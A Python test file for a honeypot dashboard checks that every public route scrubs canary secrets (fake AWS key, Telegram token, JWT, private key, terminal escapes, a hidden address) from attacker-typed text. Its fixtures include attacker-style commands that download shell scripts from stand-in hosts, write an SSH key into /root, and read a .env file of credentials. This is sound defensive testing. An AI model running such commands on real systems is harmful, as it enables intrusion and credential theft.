"""The publication seam (redact.publicize_*, MASTERPLAN 9.1, audit B2, B3, B7, M31).

Canary values are seeded into a temporary store the way a visitor would leave them: typed inside
commands, sent as logins, shown back by a decoy. Then every public route that serves visitor text
is fetched and none of the canaries may survive: a dashboard.hide address (plain and defanged), an
address that is not the visitor's own, an AWS key, a Telegram bot token, a JWT, a PEM private key,
a terminal escape, a bidi override and a planted credential.

The routes are checked twice: with the scrub middleware in place, and with it passing everything
through, so the seam alone is shown to hold. Every token below is built from fragments and is fake.
"""
import json
import os
import tempfile
import time
import unittest
from unittest import mock

from fastapi.testclient import TestClient

from uninvited import app as app_mod, nemesiis, redact, winshell
from uninvited import store as store_mod
from uninvited.app import Hub, build_app
from uninvited.core import Config, Knock
from uninvited.feeds import FeedCache
from uninvited.redact import Scrubber, mask_password, publicize_cast, publicize_event, publicize_text
from uninvited.store import Store

NOW = int(time.time())

HIDDEN = "203.0.113.45"                          # documentation range, standing in for an address on dashboard.hide
HIDDEN_DEFANGED = HIDDEN.replace(".", "[.]")
OTHER = "198.51.100.23"                          # an address inside a command that is not the sender's
SOURCES = ("45.33.32.77", "45.33.33.78", "45.33.34.79")
SRC = SOURCES[0]

AWS = "AKIA" + "QX7T" + "PLM2" + "ZR4W" + "N8KB"
TELEGRAM = "5732419906" + ":" + "AAF" + "q8Lr2Tz0YwPmN4vK" + "7sXcB1dHjU9eGoRi"
JWT = "eyJhbGciOiJIUzI1NiJ9" + "." + "eyJzdWIiOiJjYW5hcnkifQ" + "." + "c2lnbmF0dXJlY2FuYXJ5"
PEM_BODY = "b3BlbnNzaC1rZXktdjEAAAAAcanary"
PEM = "-----BEGIN OPENSSH " + "PRIVATE KEY-----\n" + PEM_BODY + "\n-----END OPENSSH " + "PRIVATE KEY-----"
ESC = "\x1b[31m"
BIDI = "\u202e"
PLANTED = winshell.DB_PASSWORD

COMMANDS = (
    f"curl -s http://{OTHER}/x.sh -o /tmp/x.sh",
    f"wget hxxp://{HIDDEN_DEFANGED}/p.sh ; curl http://{HIDDEN}:8080/q",
    f"export AWS_ACCESS_KEY_ID={AWS}",
    f"curl https://api.telegram.org/bot{TELEGRAM}/sendMessage",
    f"curl -H 'Authorization: Bearer {JWT}' http://{OTHER}/api",
    f"printf '{PEM}' > /root/.ssh/id",
    f"echo {ESC}red{ESC} {BIDI}txt.exe",
    f"mysql -p{PLANTED}",
)

# What may never appear in any public answer, in any form. OTHER (an attacker address named in a
# command) is not here: since stage85 every attacker address is shown in full.
FORBIDDEN = (HIDDEN, HIDDEN_DEFANGED, "113[.]45", AWS, TELEGRAM,
             TELEGRAM.split(":")[1], JWT, "eyJzdWIiOiJjYW5hcnkifQ", PEM_BODY, "PRIVATE KEY", "\x1b", BIDI, PLANTED)
ADDRESSES = (Scrubber([HIDDEN], label="<hidden address>"),)


def seed(store: Store) -> None:
    """The canaries, stored with the planted-secret marker switched off, so the planted value is in
    the record as an older row or another writer could have left it."""
    with mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
        for n, ip in enumerate(SOURCES):
            for pw in (AWS, PLANTED, TELEGRAM, HIDDEN, "popular1"):
                k = Knock(proto="SSH", ip=ip, port=22, ts=NOW - 600 + n, username=HIDDEN, password=pw)
                k.lines = [("shell", c) for c in COMMANDS]
                store.record(k)
        steps = [{"cmd": c, "out": f"ran {c}", "honey": False, "prompt": "root@mail:~#", "persist": [],
                  "fetch": [{"tool": "curl", "url": f"http://{OTHER}/x.sh", "file": "x.sh"}]} for c in COMMANDS]
        steps.append({"cmd": "cat /var/www/.env", "out": f"DB_PASSWORD={PLANTED}\nAWS_KEY={AWS}", "honey": True,
                      "persist": [], "fetch": []})
        k = Knock(proto="TNET", ip=SRC, port=23, ts=NOW - 30, username="root", password="root")
        k.detail = {"emulated": "linux-shell", "shell": steps}
        k.lines = [("shell", c) for c in COMMANDS]
        store.record(k)
        for n, ip in enumerate(SOURCES):
            k = Knock(proto="IIS", ip=ip, port=80, ts=NOW - 300 + n)
            k.detail = {"exploit": nemesiis.EXPLOIT_NAME,
                        "nemesiis": {"commands": list(COMMANDS), "intents": [], "features": []}}
            k.lines = [("exploit", nemesiis.EXPLOIT_NAME), ("path", f"/x?u=http://{OTHER}/{AWS}")]
            store.record(k)


def strings(value):
    if isinstance(value, str):
        yield value
    elif isinstance(value, dict):
        for k, v in value.items():
            yield str(k)
            yield from strings(v)
    elif isinstance(value, (list, tuple)):
        for v in value:
            yield from strings(v)


ROUTES = (
    "/api/stats", "/api/feed", "/api/feed?kind=shell", "/api/feed?kind=login", "/api/boards", "/api/boards?limit=50",
    "/api/spotlight", "/api/screen", "/api/funnel", "/api/emerging?days=7", "/api/wordlist?limit=100",
    "/api/wordlist?limit=100&counts=true", "/api/campaigns", "/api/campaigns/v2", "/api/notables?hours=24",
    "/api/narrative?hours=24", "/api/offenders", "/api/unconfirmed-urls", "/api/services",
    f"/api/lookup?ip={SRC}", f"/api/case/{SRC}", f"/api/host/{SRC}/timeline", "/api/whoami",
    f"/ip/{SRC}", f"/case/{SRC}",
)


class Base:
    middleware = True
    site: dict = {}

    @classmethod
    def setUpClass(cls):
        tmp = tempfile.mkdtemp()
        db = os.path.join(tmp, "t.db")
        disclosed = time.strftime("%Y-%m-%d", time.gmtime(NOW - 3 * 86400))
        cls.cfg = Config({"database": db, "site": dict(cls.site),
                          "services": [{"proto": p, "port": port} for p, port in
                                       (("SSH", 22), ("TNET", 23), ("IIS", 8086), ("HTTP", 80))],
                          "dashboard": {"hide": [HIDDEN]},
                          "spotlight": {"enabled": True, "id": "nemesiis", "name": "NemesIIS", "disclosed": disclosed,
                                        "exploits": [nemesiis.EXPLOIT_NAME]}})
        cls.store = Store(db)
        seed(cls.store)
        cls.feeds = FeedCache(db)
        cls.feeds.refresh()
        cls.patch = mock.patch.object(Scrubber, "data", lambda self, b: b) if not cls.middleware else None
        if cls.patch:
            cls.patch.start()
        cls.client = TestClient(build_app(cls.cfg, cls.store, Hub(cls.cfg, cls.store), cls.feeds))

    @classmethod
    def tearDownClass(cls):
        if cls.patch:
            cls.patch.stop()
        cls.store.close()

    def assertClean(self, where, text, data=None):
        for bad in FORBIDDEN:
            self.assertNotIn(bad, text, f"{bad!r} in {where}")
        for addr in ADDRESSES:          # any written form: plain, [.], (.), or defanged twice
            self.assertEqual(addr.text(text), text, f"{addr.label} in {where}")
        for s in strings(data) if data is not None else ():
            for bad in FORBIDDEN:
                self.assertNotIn(bad, s, f"{bad!r} in {where}")

    def setUp(self):
        app_mod._lookup_hits.clear()        # the address routes share one per-visitor budget

    def tearDown(self):
        app_mod._lookup_hits.clear()

    def fetch(self, path):
        r = self.client.get(path, headers={"accept": "application/json"})
        self.assertIn(r.status_code, (200, 404, 503), path)
        try:
            data = r.json()
        except ValueError:
            data = None
        return r, data

    def test_every_public_route_is_clean(self):
        for path in ROUTES:
            r, data = self.fetch(path)
            self.assertClean(path, r.text, data)

    def test_the_websocket_snapshot_is_clean(self):
        with self.client.websocket_connect("/ws") as ws:
            msg = ws.receive_json()
        self.assertEqual(msg["type"], "init")
        self.assertClean("/ws init", json.dumps(msg, ensure_ascii=False), msg)

    def test_the_canaries_reached_the_routes(self):
        """Not a vacuous pass: the fixtures arrive, rewritten."""
        _r, spot = self.fetch("/api/spotlight")
        self.assertTrue(spot.get("active"), spot)
        cmds = " ".join(c["cmd"] for c in spot["commands"])
        self.assertIn("[token: aws key, redacted]", cmds)
        self.assertIn("this server", cmds)
        self.assertIn("198[.]51[.]100[.]23", cmds)           # a dropper host is shown in full
        _r, scr = self.fetch("/api/screen")
        outs = [ln.get("out") for ln in scr["session"]["lines"]]
        self.assertIn("[planted credential: database password]", outs)
        _r, feed = self.fetch("/api/feed")
        lines = " ".join(v for row in feed["feed"] for _k, v in row["lines"] if isinstance(v, str))
        self.assertIn("[token: telegram bot, redacted]", lines)
        self.assertIn("[token: jwt, redacted]", lines)
        self.assertIn("[token: private key, redacted]", lines)
        words = self.client.get("/api/wordlist?limit=100").text.splitlines()
        self.assertIn("popular1", words)

    def test_the_visitors_own_address_is_kept(self):
        _r, feed = self.fetch("/api/feed")
        self.assertIn(SRC, {row["ip"] for row in feed["feed"]})


class WithMiddleware(Base, unittest.TestCase):
    middleware = True


class SeamAlone(Base, unittest.TestCase):
    """The scrub middleware passes everything through: the seam must hold on its own."""
    middleware = False


class PasswordTiers(Base, unittest.TestCase):
    site = {"mask_passwords": True}

    def test_passwords_come_as_shown_masked_len(self):
        _r, feed = self.fetch("/api/feed?kind=login")
        pw = [row["pass"] for row in feed["feed"] if row["proto"] == "SSH"]
        self.assertTrue(pw)
        for p in pw:
            self.assertEqual(set(p), {"shown", "masked", "len"})


class DefaultShape(Base, unittest.TestCase):
    def test_passwords_stay_strings_when_the_setting_is_off(self):
        _r, feed = self.fetch("/api/feed?kind=login")
        self.assertTrue(all(isinstance(row["pass"], str) for row in feed["feed"] if row["pass"] is not None))


class PolicyUnitTests(unittest.TestCase):
    def setUp(self):
        self.hide = Scrubber([HIDDEN])

    def test_source_and_other_shown_in_full_defanged_too(self):
        out = publicize_text(f"from {SRC} to {OTHER} and {OTHER.replace('.', '[.]')}", SRC, self.hide)
        self.assertIn(SRC, out)
        self.assertIn("198.51.100.23", out)
        self.assertIn("198[.]51[.]100[.]23", out)

    def test_a_twice_defanged_address_is_still_found(self):
        twice = HIDDEN.replace(".", "[[.]]")
        self.assertEqual(publicize_text(f"wget hxxp://{twice}/a", None, self.hide), "wget hxxp://this server/a")
        self.assertEqual(publicize_text(f"ping {OTHER.replace('.', '[[.]]')}"), "ping 198[.]51[.]100[.]23")

    def test_ipv6_other_is_shown(self):
        self.assertEqual(publicize_text("ping 2001:db8:5:6::7", None, None), "ping 2001:db8:5:6::7")

    def test_times_and_versions_are_left(self):
        for s in ("at 12:30:45", "version 10.0.19041.1", "std::cout"):
            self.assertEqual(publicize_text(s), s)

    def test_urls_are_defanged(self):
        self.assertEqual(publicize_text("get https://example.com/a.sh"), "get hxxps://example[.]com/a.sh")

    def test_escape_and_bidi_are_stripped(self):
        out = publicize_text("a\x1b[31mb\x1b]52;c;ZXZpbA==\x07c\u202ed\u2066e\x9b2Jf")
        self.assertEqual(out, "abcdef")

    def test_base64_wrapped_token_is_found(self):
        import base64
        blob = base64.b64encode(f"key={AWS} more".encode()).decode()
        self.assertEqual(publicize_text(f"echo {blob} | base64 -d"), "echo [token: aws key, redacted] | base64 -d")

    def test_idempotent(self):
        once = publicize_text(" ; ".join(COMMANDS), SRC, self.hide)
        self.assertEqual(publicize_text(once, SRC, self.hide), once)

    def test_planted_line_keeps_only_the_label(self):
        lines = publicize_cast([{"cmd": "cat .env", "out": f"x={PLANTED}", "honey": True}], SRC, self.hide)
        self.assertEqual(lines[0]["out"], "[planted credential: database password]")
        self.assertEqual(lines[0]["planted"], "database password")
        self.assertNotIn(PLANTED, json.dumps(lines))

    def test_event_shape_is_kept(self):
        ev = {"ip": SRC, "user": HIDDEN, "pass": AWS, "cred": f"{HIDDEN}:{AWS}", "lines": [["shell", COMMANDS[0]]],
              "isp": "x", "lat": 1.5}
        out = publicize_event(ev, self.hide)
        self.assertEqual(set(out), set(ev))
        self.assertEqual(out["user"], "this server")
        self.assertEqual(out["cred"], "this server:[token: aws key, redacted]")
        self.assertEqual(out["lat"], 1.5)
        masked = publicize_event({"ip": SRC, "pass": "kangaroo9", "cred": "a:kangaroo9", "user": "a"}, None, True)
        self.assertEqual(masked["pass"], {"shown": "k" + "\u2022" * 8, "masked": True, "len": 9})
        self.assertEqual(mask_password("123456", True), {"shown": "123456", "masked": False, "len": 6})

    def test_textsafe_and_redact_agree(self):
        from uninvited.textsafe import clean
        self.assertEqual(clean("a\x1b[1mb\u202ec"), "abc")
        self.assertIs(redact.clean, clean)


if __name__ == "__main__":
    unittest.main()
